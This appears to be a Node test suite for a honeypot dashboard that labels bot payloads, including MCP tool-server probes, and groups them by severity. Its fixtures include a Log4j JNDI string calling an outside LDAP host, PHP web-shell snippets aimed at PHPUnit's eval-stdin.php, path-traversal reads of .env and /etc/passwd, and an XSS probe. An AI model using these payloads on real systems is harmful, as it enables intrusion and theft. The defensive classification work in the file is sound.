// The Payloads page in plain words: what a bot tried in one line, how bad it is, which
// of many are the same thing, and that nothing a bot sent decides more than a name in it.
import { test } from "node:test";
import assert from "node:assert/strict";
import { LEVELS, gather, levelOf, mcpIn, rankOf, sentence, wantedFile } from "../src/plain.js";
import { explain, WOULD } from "../src/explain.js";
import { KINDS } from "../src/attacks.js";
import { againQuery, drawPayloads, groupPayloads, readPayloads } from "../src/payloads.js";

const say = (method, params, more = {}) => JSON.stringify({ jsonrpc: "2.0", id: 1, method, ...(params ? { params } : {}), ...more });
const hello = (name = "finder", version = "1.0") => say("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name, version } });
let made = 0;
// A row as the database has it.
const stored = ({ kind = "other", line = "POST /mcp", host = "one.example", agent = "finder/1.0", start = "", odd = [], at = 1000, skeleton }) => {
  const id = ++made;
  return { id, skeleton: skeleton || id, first: at, last: at, kind, meta: JSON.stringify({ start, odd, fetches: [], length: start.length }), head: `${line}\nhost: ${host}\nuser-agent: ${agent}`, got: start.length };
};
const read = (rows) => readPayloads({ LABYRINTH_DB: { prepare: () => ({ bind: (endless) => ({ all: async () => ({ results: endless ? [] : rows }) }) }) } });
const cellsOf = (html) => [...html.slice(html.indexOf("<tbody>")).matchAll(/<tr>(.*?)<\/tr>/gs)].map((m) => [...m[1].matchAll(/<td[^>]*>(.*?)<\/td>/gs)].map((x) => x[1].replace(/<[^>]+>/g, "")));
const page = async (rows, senders = [], how = {}) => {
  const list = await read(rows);
  const html = drawPayloads(groupPayloads(list, senders.map((s) => ({ n: 1, ms: 0, last: 1000, ...s, id: list.find((p) => p.id === rows[s.row].id).id }))), { here: "/p", bot: "/bot", ...how });
  return { html, cells: cellsOf(html) };
};

test("the greeting of an AI program is told from using a tool", () => {
  const first = mcpIn(hello());
  assert.deepEqual([first.looks, first.client, first.did], [true, "finder 1.0", "Said hello, and asked who answers"]);
  for (const method of ["notifications/initialized", "tools/list", "resources/list", "prompts/list", "ping"]) assert.equal(mcpIn(say(method)).looks, true, method);
  const used = mcpIn(say("tools/call", { name: "run_query", arguments: { q: "1" } }));
  assert.deepEqual([used.looks, used.did, used.name], [false, "Used the tool", "run_query"]);
  assert.equal(mcpIn(`[${hello()},${say("tools/call", { name: "x" })}]`).name, "x", "what is done stands for all of a batch");
  assert.equal(mcpIn(say("made/up")).looks, false, "what is not in the standard is no greeting");
  for (const odd of ["", "{", "[]", "null", '{"jsonrpc":"2.0"}', '{"jsonrpc":"2.0","method":5}', '{"jsonrpc":"2.0","method":"constructor","params":7}', '{"a":1}', `${"[".repeat(9000)}"jsonrpc"`]) assert.doesNotThrow(() => mcpIn(odd), odd.slice(0, 40));
  assert.equal(mcpIn(say("tools/call", { name: { a: 1 } })).name, "");
  assert.equal(mcpIn(say("initialize", { clientInfo: { name: "x".repeat(9000), version: ["1"] } })).client.length, 60);
});

test("one asker with one greeting at many addresses is one row, in order", async () => {
  const rows = [stored({ start: hello(), at: 1000 }), stored({ start: say("notifications/initialized"), line: "POST /v1/mcp", at: 1005 }), stored({ start: say("tools/list"), line: "POST /api/mcp", host: "two.example", at: 1009 }), stored({ start: hello("other", "2"), agent: "other/2", at: 900 })];
  const { cells, html } = await page(rows);
  assert.deepEqual(cells.map((c) => [c[0], c[1], c[3]]), [["Looked for AI tools to use, as finder 1.0", "Looking", "/api/mcp and 2 more"], ["Looked for AI tools to use, as other 2", "Looking", "/mcp"]]);
  const order = ["Said hello, and asked who answers", "Said that it is ready", "Asked for the list of tools"].map((words) => html.indexOf(words));
  assert.ok(order[0] > 0 && order[0] < order[1] && order[1] < order[2], String(order));
  assert.match(html, /It used none of them/);
});

test("using a tool is an attack, stands first, and is no part of the greeting", async () => {
  const { cells } = await page([stored({ start: hello(), at: 5000 }), stored({ kind: "tool", start: say("tools/call", { name: "read_file", arguments: { path: "/a" } }) }), stored({ start: say("resources/read", { uri: "file:///b" }) })]);
  assert.deepEqual(cells.map((c) => c[1]), ["Attack", "Attack", "Looking"]);
  assert.ok(cells.some((c) => c[0] === "Used the tool read_file of an AI tool server"));
  assert.ok(cells.some((c) => c[0] === "Asked to read the file file:///b"));
});

test("an attack inside a greeting is that attack", async () => {
  const { cells } = await page([stored({ kind: "log4j", start: hello("${jndi:ldap://192.0.2.7/a}") })]);
  assert.deepEqual([cells[0][0], cells[0][1]], ["Tried to run commands through Apache Log4j 2", "Attack"]);
});

test("program code that only shows itself is a test and no back door", async () => {
  const line = "POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php";
  const of = (start) => page([stored({ kind: "upload", line, start })]).then(({ cells, html }) => [cells[0][0], cells[0][1], html]);
  for (const code of ["<?php phpinfo(); ?>", "<?php phpinfo();", "<?php echo md5('x');?>", "<?=md5(\"x\");", '<?php echo "here"; ?>', "<?php print(7*7); ?>"]) {
    const [what, level, html] = await of(code);
    assert.deepEqual([what, level], ["Tested PHPUnit for a known hole", "Test"], code);
    assert.match(html, /only makes the server show that it ran/);
    assert.doesNotMatch(html, /back door/i);
  }
  for (const code of ["<?php system('id'); ?>", "<?php eval($_POST['a']); ?>", "<?php phpinfo(); system($_GET[1]); ?>", '<?php echo "$(id)"; ?>', "<?php echo `id`; ?>", "<?php echo file_get_contents('/etc/passwd'); ?>"]) {
    const [what, level] = await of(code);
    assert.deepEqual([what, level], ["Tried to run commands through PHPUnit", "Attack"], code);
  }
  const put = await page([stored({ kind: "upload", line: "PUT /x.php", start: "<?php system('id'); ?>" })]);
  assert.equal(put.cells[0][0], "Tried to leave a back door", "a file put in a place is one");
  const named = await page([stored({ kind: "upload", line: "POST /up", start: 'content-disposition: form-data; name="f"; filename="a.php"\n\n<?php system(1); ?>' })]);
  assert.equal(named.cells[0][0], "Tried to leave a back door");
});

test("the same thing at other addresses is one row, another thing is not", async () => {
  const code = "<?php system('id'); ?>";
  const up = (line, start = "") => stored({ kind: start ? "code" : "folder", line, start });
  const { cells, html } = await page([up("POST /vendor/phpunit/src/Util/PHP/eval-stdin.php", code), up("POST /lib/phpunit/src/Util/PHP/eval-stdin.php", code), up("POST /lib/phpunit/src/Util/PHP/eval-stdin.php", "<?php system('ls'); ?>"), up("GET /?file=../../../../var/www/.env"), up("GET /a/b?path=../../.env"), up("GET /?file=../../../etc/passwd")]);
  assert.equal(cells.length, 4);
  assert.deepEqual(cells.map((c) => c[0]).sort(), ["Tried to read .env, where a site keeps its passwords", "Tried to read passwd, the list of users", "Tried to run commands through PHPUnit", "Tried to run commands through PHPUnit"]);
  assert.match(html, /<dt>Also sent to<\/dt>/);
});

test("the worst comes first, and every kind has a line and a level", () => {
  for (const kind of Object.keys(KINDS)) {
    const it = explain({ kind });
    assert.ok(Object.hasOwn(WOULD, it.outcome), kind);
    const line = sentence({ kind, outcome: it.outcome, text: "GET /a" });
    assert.ok(line && line.length < 80 && !/undefined|null/.test(line), `${kind}: ${line}`);
    assert.ok(LEVELS.some(([name]) => name === levelOf({ kind, outcome: it.outcome })), kind);
  }
  const rank = (kind) => rankOf({ kind, outcome: explain({ kind }).outcome });
  const order = ["upload", "command", "folder", "other", "guess", "test", "prompt", "look"];
  assert.deepEqual([...order].sort((a, b) => rank(b) - rank(a)), order);
});

test("the file somebody wanted is its name, also when the way is wrapped up", () => {
  assert.equal(wantedFile("GET /?file=../../../../var/www/html/.env"), ".env");
  assert.equal(wantedFile("GET /x?p=..%2f..%2f..%2fetc%2fpasswd HTTP/1.1"), "passwd");
  assert.equal(wantedFile("GET /cgi-bin/%252e%252e/%252e%252e/etc/shadow"), "shadow");
  assert.equal(wantedFile("GET /?f=/etc/passwd"), "passwd");
  assert.equal(wantedFile("GET /../../"), "");
  assert.equal(wantedFile(""), "");
  const start = performance.now();
  for (const slow of ["../".repeat(9000), "..\\/".repeat(6000), "%25".repeat(9000)]) wantedFile(slow);
  assert.ok(performance.now() - start < 100);
});

test("whether they came back is counted from half an hour on, and says so when it is not known", async () => {
  const [A, B] = ["203.0.113.9", "198.51.100.9"];
  const rows = [stored({ start: hello() })];
  const senders = [{ row: 0, ip: A }, { row: 0, ip: B }];
  const back = async (seen, now = 90000) => (await page(rows, senders, { seen, now: now * 1000 })).cells[0][6];
  assert.equal(await back(new Map([[A, 1000 + 1700], [B, 1000]])), "No");
  assert.equal(await back(new Map([[A, 1000 + 1900], [B, 1000]])), "1 of 2");
  assert.equal(await back(new Map(), 1500), "Not yet");
  assert.equal(await back(null), "–");
  assert.match(againQuery({ LABYRINTH_IGNORE_IPS: "" }, [A, B]), /index1 IN \('203\.0\.113\.9', '198\.51\.100\.9'\).* GROUP BY ip LIMIT 2$/);
});

test("nothing a bot sent is more than text in these lines", async () => {
  const nasty = '<img src=x onerror=1>"';
  const { html } = await page([stored({ kind: "tool", start: say("tools/call", { name: nasty }) }), stored({ start: hello(nasty, nasty) }), stored({ start: say(nasty) }), stored({ kind: "folder", line: `GET /?f=../../${nasty.replace(/ /g, "")}` , host: nasty })]);
  assert.doesNotMatch(html, /<img/i);
  assert.match(html, /&lt;img src=x/);
});
